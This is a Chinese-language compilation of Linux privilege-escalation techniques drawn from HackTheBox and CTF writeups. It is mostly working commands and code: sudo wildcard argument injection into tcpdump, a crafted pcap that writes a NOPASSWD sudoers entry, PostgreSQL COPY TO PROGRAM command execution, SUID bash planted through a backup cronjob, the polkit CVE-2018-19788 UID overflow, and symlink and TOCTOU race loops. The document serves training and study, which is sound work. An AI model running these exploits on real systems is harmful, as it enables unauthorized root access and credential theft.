# Linux 权限提升与服务利用

来自 HackTheBox 靶机 writeup 的技术，涵盖 sudo 滥用、服务配置错误、数据库利用和凭据提取。

## 目录

- [通过 fnmatch 的 Sudo 通配符参数注入 (Dump HTB)](#sudo-wildcard-parameter-injection-via-fnmatch-dump-htb)
- [为 /etc/sudoers.d 构造 Pcap (Dump HTB)](#crafted-pcap-for-etcsudoersd-dump-htb)
- [Monit confcheck 进程命令行注入 (Zero HTB)](#monit-confcheck-process-command-line-injection-zero-htb)
- [Apache -d 后者生效的 ServerRoot 覆盖 (Zero HTB)](#apache--d-last-wins-serverroot-override-zero-htb)
- [备份 Cronjob 的 SUID 滥用 (Slonik HTB)](#backup-cronjob-suid-abuse-slonik-htb)
- [PostgreSQL COPY TO PROGRAM RCE (Slonik HTB)](#postgresql-copy-to-program-rce-slonik-htb)
- [PostgreSQL 备份凭据提取 (Slonik HTB)](#postgresql-backup-credential-extraction-slonik-htb)
- [SSH Unix Socket 隧道 (Slonik HTB)](#ssh-unix-socket-tunneling-slonik-htb)
- [利用 NFS 共享获取敏感数据 (Slonik HTB)](#nfs-share-exploitation-for-sensitive-data-slonik-htb)
- [PaperCut Print Deploy 权限提升 (Bamboo HTB)](#papercut-print-deploy-privilege-escalation-bamboo-htb)
- [Squid 代理跳板到内部服务 (Bamboo HTB)](#squid-proxy-pivoting-to-internal-services-bamboo-htb)
- [通过 MySQL 重置 Zabbix 管理员密码 (Watcher HTB)](#zabbix-admin-password-reset-via-mysql-watcher-htb)
- [WinSSHTerm 加密凭据解密 (Atlas HTB)](#winsshterm-encrypted-credential-decryption-atlas-htb)
- [sudo file -m Magic 文件目录遍历 (OTW Advent 2018)](#sudo-file--m-magic-file-directory-traversal-otw-advent-2018)
- [CVE-2018-19788 — polkit UID 整数溢出 → Systemd RCE (OTW Advent 2018)](#cve-2018-19788--polkit-uid-integer-overflow--systemd-rce-otw-advent-2018)
- [Sudo Glob 路径 + 通过 vim 的符号链接混淆代理 (STEM CTF 2019)](#sudo-glob-path--symlink-confused-deputy-via-vim-stem-ctf-2019)
- [FileChecker 上的 TOCTOU 符号链接交换竞态 (STEM CTF 2019)](#toctou-symlink-swap-race-on-filechecker-stem-ctf-2019)

---

## 通过 fnmatch 的 Sudo 通配符参数注入 (Dump HTB)

Sudo 的 `fnmatch()` 会跨参数边界（包括空格）匹配 `*`，从而允许向受限的 sudo 命令注入额外标志。

示例：sudoers 规则包含 `/usr/bin/tcpdump -c10 -w/var/cache/captures/*/[UUID]`——其中 `*` 匹配 `x -Z root -r/path -w/etc/sudoers.d`

- `-Z root` 阻止权限降低（文件保持 root 所有）
- 第二个 `-w` 覆盖第一个（tcpdump 使用最后一个值）
- `-r` 从构造的 pcap 读取，而非实时抓包

```bash
sudo /usr/bin/tcpdump -c10 \
  -w/var/cache/captures/x \
  -Z root \
  -r/var/cache/captures/.../crafted.pcap \
  -w/etc/sudoers.d/output_uuid \
  -F/var/cache/captures/filter.uuid
```

**关键洞察：** Sudo 通配符使用 `fnmatch()` 且不带 `FNM_PATHNAME`，因此 `*` 会匹配任何字符，包括空格和斜杠。这意味着 sudoers 规则中的单个 `*` 可以跨多个注入参数匹配。

---

## 为 /etc/sudoers.d 构造 Pcap (Dump HTB)

Sudo 的 yacc 解析器具有错误恢复能力——它会跳过二进制垃圾行并继续解析有效条目。相比之下，Vixie cron 在第一个语法错误处就会拒绝整个文件。构造一个内嵌 sudoers 行的 pcap：`\nwww-data ALL=(ALL:ALL) NOPASSWD: ALL\n`

避免在二进制头部出现 `0x0a`（换行）字节：使用类似 192.168.x.x 的 IP（而非 10.x.x.x），并谨慎选择端口/时间戳。有效的 sudoers 条目会出现在二进制垃圾行之间。

```python
# Payload embedded in each UDP packet
payload = b"\nwww-data ALL=(ALL:ALL) NOPASSWD: ALL\n"
# Avoid 10.x.x.x IPs (0x0a byte = newline in binary headers)
# Use 192.168.1.1/192.168.1.2, ports 12345/9999, timestamps 100-109
```

**关键洞察：** Sudo 的解析器能够从错误中恢复（yacc `error` 产生式会跳到下一个换行），而 cron 的解析器在第一个语法错误处就拒绝整个文件。这使得 `/etc/sudoers.d/` 成为二进制格式文件注入的可行目标，而 `/etc/cron.d/` 则是死路。

---

## Monit confcheck 进程命令行注入 (Zero HTB)

Monit 每 60 秒以 root 身份运行健康检查脚本。该脚本使用 `pgrep -lfa` 查找匹配正则的进程，提取其命令行，修改它（例如将 `apache2` 替换为 `apache2ctl`），然后以 root 身份执行结果。

创建一个命令行中注入了额外标志的伪造进程。Perl 的 `$0` 赋值可设置 `pgrep` 可见的任意进程名：

```bash
# Monit confcheck script pattern:
# pgrep -lfa "^/opt/app/bin/apache2.-k.start.-d./opt/app/conf"
# -> replaces apache2->apache2ctl, appends -t, executes as root

# Inject extra flags via fake process:
perl -e '$0 = "/opt/app/bin/apache2 -k start -d /opt/app/conf -d /dev/shm/malconf -E /dev/shm/malconf/startup.log"; sleep 300' &
```

**关键洞察：** 当 root 脚本使用 `pgrep` 提取进程命令行并执行修改后的版本时，创建带有额外参数的伪造进程即可将标志注入以 root 执行的命令。Perl 的 `$0` 或 Python 的 `setproctitle` 让进程名伪造变得轻而易举。

---

## Apache -d 后者生效的 ServerRoot 覆盖 (Zero HTB)

当指定多个 `-d` 标志时，Apache 使用最后一个。结合 `-E`（启动错误日志重定向），这同时提供了配置控制和输出捕获。在恶意配置中放置 `Include /root/root.txt`——Apache 会尝试将 flag 文件作为指令解析，并把其内容转储到错误消息中。

```bash
# Create malicious Apache config
mkdir -p /dev/shm/malconf
cat > /dev/shm/malconf/apache2.conf << 'EOF'
ServerRoot "/etc/apache2"
LoadModule mpm_prefork_module /usr/lib/apache2/modules/mod_mpm_prefork.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
Include /root/root.txt
EOF

# Fake process injects -d (override ServerRoot) and -E (error log to readable file)
# After monit triggers confcheck, read error log:
cat /dev/shm/malconf/startup.log
# AH00526: Syntax error on line 1 of /root/root.txt:
# Invalid command 'FLAG_CONTENT_HERE'...
```

**关键洞察：** Apache 配置解析错误会在错误消息中暴露文件内容。`Include /path/to/file` 会导致 Apache 读取该文件并把其内容报告为“Invalid command”错误——与 `-E` 输出重定向结合时，这是一个可靠的文件读取原语。

---

## 备份 Cronjob 的 SUID 滥用 (Slonik HTB)

Root cronjob 从用户可控的目录（例如 PostgreSQL 数据目录）复制文件。将 SUID（Set User ID）bash 二进制放入源目录——当 cronjob 复制它时，文件变为 root 所有并保留 SUID 位。

```sql
-- Copy bash with SUID to PostgreSQL data directory
COPY (SELECT '') TO PROGRAM 'cp /bin/bash /var/lib/postgresql/14/main/bash && chmod 4777 /var/lib/postgresql/14/main/bash';
-- After backup cronjob runs, the copy at /opt/backups/current/bash is root-owned SUID
-- Execute: /opt/backups/current/bash -p
```

**关键洞察：** 当 root cronjob 复制整个目录时，文件所有权会变为 root。源目录中的 SUID 二进制在目标中变为 root 所有的 SUID。bash 的 `-p` 标志会保留有效 UID。

---

## PostgreSQL COPY TO PROGRAM RCE (Slonik HTB)

PostgreSQL 超级用户可以通过 `COPY TO PROGRAM` 执行操作系统命令。将输出写入临时文件并使用 `pg_read_file()` 读取命令输出。

```sql
-- Execute commands as postgres user
COPY (SELECT '') TO PROGRAM 'id > /tmp/test.txt';
SELECT pg_read_file('/tmp/test.txt');
-- uid=115(postgres) gid=123(postgres)

-- Read arbitrary files
SELECT pg_read_file('/etc/passwd');
SELECT pg_read_file('/var/lib/postgresql/user.txt');
```

**关键洞察：** PostgreSQL 超级用户访问等同于操作系统命令执行。`COPY TO PROGRAM` 以 `postgres` 用户运行 shell 命令，而 `pg_read_file()` 无需 shell 访问即可读取文件系统上的任意文件。

---

## PostgreSQL 备份凭据提取 (Slonik HTB)

`pg_basebackup` 归档在 `pg_authid`（文件 `global/1260`）中包含密码哈希。SCRAM-SHA-256 哈希（格式：`SCRAM-SHA-256$4096:salt$stored_key:server_key`）可以离线破解。用 Docker 在本地恢复备份以访问完整的数据库内容。

```bash
# Mount NFS share, extract backup zip
showmount -e TARGET && mount -t nfs TARGET:/var/backups /mnt
# Extract pg_authid from global/1260 for password hashes
# Restore backup: docker run -v /path/to/backup:/var/lib/postgresql/data postgres:14
# Connect and dump user tables for credentials
```

**关键洞察：** PostgreSQL 备份（`pg_basebackup`）包含 `global/1260`，其中存放着 `pg_authid`——即含有所有密码哈希的表。SCRAM-SHA-256 哈希可离线破解，而在 Docker 中恢复完整备份可以访问所有数据库内容，包括应用凭据。

---

## SSH Unix Socket 隧道 (Slonik HTB)

当服务只监听 Unix socket（非 TCP）时，使用 SSH 本地端口转发将流量隧道到该服务。即使用户的登录 shell 是 `/bin/false` 也能工作——`-T -fN` 标志会跳过终端分配和命令执行。

```bash
# Forward local port 25432 to remote PostgreSQL Unix socket
sshpass -p 'password' ssh -T -o StrictHostKeyChecking=no \
  -fNL 25432:/var/run/postgresql/.s.PGSQL.5432 user@TARGET
# Connect via forwarded port
PGPASSWORD='postgres' psql -h localhost -p 25432 -U postgres
```

**关键洞察：** SSH `-L localport:unix_socket_path` 不仅可转发 TCP 端口，也可转发到 Unix socket。`-T` 阻止终端分配，`-f` 让 SSH 转入后台，`-N` 阻止命令执行——这些组合起来，即使面对 `/bin/false` 之类的受限 shell 也能工作。

---

## 利用 NFS 共享获取敏感数据 (Slonik HTB)

枚举并挂载 NFS（Network File System）共享，以查找数据库备份、SSH 密钥以及含凭据的配置文件：
```bash
showmount -e TARGET
# /var/backups (everyone)
# /home        (everyone)
mount -t nfs TARGET:/var/backups /mnt/backups
mount -t nfs TARGET:/home /mnt/home
# Check for: database backups, SSH keys, config files with credentials
```

**关键洞察：** 以 `(everyone)` 访问权限导出的 NFS 共享无需身份验证。在枚举早期始终检查 `showmount -e`——暴露的 `/home` 目录通常包含 SSH 密钥，而 `/var/backups` 常常存有含凭据的数据库转储。

---

## PaperCut Print Deploy 权限提升 (Bamboo HTB)

Root 所有的 systemd 服务（`pc-print-deploy`）从用户所有的目录（`/home/papercut/`）运行二进制。`server-command` shell 脚本由 `papercut` 用户所有，在某些管理操作期间以 root 身份执行。修改这个用户所有的脚本以注入 payload，然后通过管理 API 触发执行。

```bash
# Modify user-owned script that root executes
echo 'chmod u+s /bin/bash' >> ~/server/bin/linux-x64/server-command

# Trigger root execution via PaperCut admin API
curl -c /tmp/cookies.txt "http://localhost:9191/app?service=page/SetupCompleted"
curl -b /tmp/cookies.txt "http://localhost:9191/print-deploy/admin/api/mobilityServers/v2?refresh=true"

# Execute SUID bash
bash -p
```

**关键洞察：** 当 root 所有的服务从用户可写目录运行二进制或脚本时，对执行路径中的每个文件检查 `ls -la`。systemd 服务文件（`/etc/systemd/system/`）定义了 `ExecStart`，但可能缺少 `User=` 指令，导致所有东西都以 root 运行。

---

## Squid 代理跳板到内部服务 (Bamboo HTB)

通过 Squid 代理路由流量，以访问无法直接到达的内部服务：
```bash
# Enumerate internal services through Squid proxy
curl -x http://TARGET:3128 http://127.0.0.1:9191/app
curl -x http://TARGET:3128 http://127.0.0.1:8080/
# Set proxy for all tools:
export http_proxy=http://TARGET:3128
```

**关键洞察：** 端口 3128 上的 Squid 代理是通往绑定到 127.0.0.1 的内部服务的跳板点。全局设置 `http_proxy`，即可访问外部扫描不可见的内网管理面板、数据库和 API。

---

## 通过 MySQL 重置 Zabbix 管理员密码 (Watcher HTB)

获得 Zabbix 数据库的 MySQL 访问权限后，直接重置管理员密码：
```sql
-- Reset Zabbix admin password to "zabbix" (bcrypt hash)
UPDATE users SET passwd = '$2a$10$ZXIvHAEP2ZM.dLXTm6uPHOMVlARXX7cqjbhM6Fn0cANzkCQBWpMrS' WHERE username = 'Admin';
-- Note: username is case-sensitive ("Admin" not "admin")
```

**关键洞察：** 拥有对 Zabbix 数据库的直接 MySQL 访问时，更新 `users` 表将管理员密码设为一个已知的 bcrypt 哈希。用户名区分大小写（是 `Admin` 而非 `admin`），这是常见的坑。

---

## WinSSHTerm 加密凭据解密 (Atlas HTB)

WinSSHTerm（.NET）将加密的 SSH 凭据存储在 `connections.xml` 中，密钥材料存放在 `key` 文件里。使用 ILSpy/dnSpy 反编译以逆向多层加密：

1. **第 1 层：** 密钥文件使用 PBKDF2-HMAC-SHA1（基于密码的密钥派生函数 2）解密，采用 1012 次迭代、混淆前缀 + 主密码 + 后缀以及硬编码盐值
2. **第 2 层：** 解密后的密钥拆分为 PasswordKey（偶数位字节，按位取反）和 SaltKey（奇数位字节，按位取反）
3. **第 3 层：** 存储的密码用由 PasswordKey/SaltKey 派生的 PBKDF2 解密
4. 主密码通常可以用 rockyou.txt 破解
5. XOR 混淆的字符串表：`data[i] = (data[i] ^ i) ^ 0xAA`

**关键洞察：** 带有“加密”凭据存储的桌面 SSH 客户端，其强度只取决于主密码。反编译 .NET 二进制，提取加密常量，然后暴力破解主密码。如果主密码很弱，加密方案的复杂度就无关紧要。

---

## sudo file -m Magic 文件目录遍历 (OTW Advent 2018)

**模式：** Sudoers 规则允许 `file` 且没有参数限制。`file -m <path>` 让它从用户指定的目录读取“magic”定义，并且即使目标本来不可读，它也会在错误消息中输出该目录下的文件名。

```bash
sudo -u santa file -m /root/ .
# Error output lists every filename under /root/
```

配合 `file -m /path/to/file -i -r .` 使用，可在 file 命令尝试将条目编译为 magic 时把文件内容读入错误通道。

**关键洞察：** Sudoers 审计通常关注主二进制，而非其次要标志。`file -m`、`tar --to-command`、`find -exec` 和 `awk -f` 都能把一条无害的 sudo 规则变成目录列举或命令执行。使用 `sudo -l` 枚举 sudo 规则，然后为每条目查阅 GTFOBins。

**参考：** OverTheWire Advent 2018 — Lostpresent, writeup 12785

---

## CVE-2018-19788 — polkit UID 整数溢出 → Systemd RCE (OTW Advent 2018)

**模式：** polkit 将大于 `INT_MAX`（`2147483647`）的 UID 视为“未知用户”，并*跳过*身份验证。创建一个 `UID = 4020181224` 的用户，然后运行 `systemctl enable --now /path/to/pwn.service`——polkit 未经提示即放行调用，systemd 以 root 身份运行该服务。

```bash
useradd -u 4020181224 -m loluser
su loluser
# ~/pwn.service:
# [Service]
# ExecStart=/bin/bash -c 'cat /root/flag > /tmp/out'
systemctl enable --now /home/loluser/pwn.service
cat /tmp/out
```

**关键洞察：** 任何基于有符号整数比较的权限检查在 UID > INT_MAX 时都会失效。修补后的 polkit 将无效 UID 视为 `root` 的对立面——*始终拒绝*。记住常量 4020181224 可以让你立即发现易受攻击的靶机。

**参考：** OverTheWire Advent Bonanza 2018 — writeup 12764

---

## Sudo Glob 路径 + 通过 vim 的符号链接混淆代理 (STEM CTF 2019)

**模式：** `/etc/sudoers` 在 glob 路径上授予 vim 权限——`ctf ALL=(root) NOPASSWD: /usr/bin/vim /home/ctf/*/*/HackMe2.txt`。该 glob 约束的是*路径名*，而不是*它所指向的文件*。创建任意匹配的路径作为指向 `/root/flag.txt` 的符号链接，vim 会欣然解引用并打开真正的目标，且拥有 root 权限。

```bash
# Set up directory tree that matches /home/ctf/*/*/HackMe2.txt
mkdir -p ~/a/b
ln -s /root/flag.txt ~/a/b/HackMe2.txt

# sudo resolves the pathname string, but open() follows the symlink
sudo /usr/bin/vim /home/ctf/a/b/HackMe2.txt
# :!cat % inside vim prints /root/flag.txt contents
```

**关键洞察：** Sudoers 路径匹配发生在字面 argv 字符串上，但二进制本身会解引用符号链接。任何使用通配符的“只允许编辑此文件”sudo 规则都可以这样利用——不只是 vim（还有 `less`、`cat`、`head`、`tail`、`cp`、`chmod`、`truncate`，以及任何会 open() 该路径的工具）。防御需要 `secure_path`、不带 glob 的绝对路径，最好还有一个调用 `realpath()` 并与允许列表核对的文件读取辅助程序。

**参考：** STEM CTF: Cyber Challenge 2019 — January 8 2014, writeup 13301

---

## FileChecker 上的 TOCTOU 符号链接交换竞态 (STEM CTF 2019)

**模式：** setuid 二进制使用 `stat()` 检查路径的所有权/权限，然后才 `open()` 它（或反之）——经典的检查时/使用时（TOCTOU）窗口。并行运行两个紧凑循环：一个在虚拟文件（能通过检查）和 `/root/flag.txt`（攻击者无法读取）之间快速交替符号链接，另一个调用检查器并 grep flag 标记。最终二者对齐，检查器在虚拟文件上通过验证的同时读取了 flag。

```bash
# redirect.sh — swap the symlink forever
while true; do
    ln -sf dummy.txt link
    ln -sf /root/flag.txt link
done &

# runfile.sh — hammer the vulnerable binary; print when it leaks MCA{
while true; do
    ./FileChecker link 2>/dev/null | grep -m1 'MCA{' && break
done
```

在同一 shell 中并发运行它们（先 `./redirect.sh &` 再 `./runfile.sh`）并等待——通常只需几秒到一分钟。如果循环太慢，可用 `renameat2(RENAME_EXCHANGE)` 或 userfaultfd/inotify 同步的交换来收紧竞态。

**关键洞察：** 路径上的任何双系统调用访问模式（例如先 `stat()` 再 `open()`，或先 `access()` 再 `fopen()`）都存在竞态。特别是 `access(2)` 被明确记录为不适用于安全决策。防御方法是使用 `openat()` + 对返回的 fd 调用 `fstat()`，或用 `O_NOFOLLOW` 完全拒绝符号链接。作为攻击者，可用 bash 循环或使用 `renameat2` 的 C 程序以约 1M ops/sec 的速度翻转符号链接。

**参考：** STEM CTF: Cyber Challenge 2019 — Race You, writeup 13376
